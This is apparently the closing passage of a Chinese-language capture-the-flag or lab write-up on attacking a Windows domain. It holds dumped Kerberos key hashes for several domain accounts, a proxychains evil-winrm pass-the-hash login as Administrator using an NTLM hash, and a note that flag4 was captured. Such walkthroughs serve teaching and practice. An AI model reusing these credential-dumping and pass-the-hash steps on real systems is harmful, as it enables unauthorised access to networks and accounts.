tianshengli:aes256-cts-hmac-sha1-96:86dd2340322e692dc84a55b58a071193c61aa9f42ccb5313b1e9faea32901a17
tianshengli:aes128-cts-hmac-sha1-96:a48d66d1a413fbac7a84dd8b36f0018d
tianshengli:des-cbc-md5:3b5b76839b15b691
tianshi:aes256-cts-hmac-sha1-96:42a569ceee74f3ffeed1ec3660e38240154ec993d3dced11210ed9fd4c2ffcd3
tianshi:aes128-cts-hmac-sha1-96:38cd8b41da38afbade0a00993f4d7bbb
tianshi:des-cbc-md5:49d0c4d93861732f
tianlong:aes256-cts-hmac-sha1-96:d1ce4031b5d242c4e6e24831e69dd78147eb7ade76e2cda79459ee10e77e5477
tianlong:aes128-cts-hmac-sha1-96:860569a4d25b4649055da07b96d2e41f
tianlong:des-cbc-md5:e9464389858c0ba1
[*] Cleaning up...
```

登录

text复制

```
proxychains evil-winrm -i 172.22.14.11 -u Administrator -H "70c39b547b7d8adec35ad7c09fb1d277"
```

拿到flag4

![image-20250425161429849](./images/14.webp)
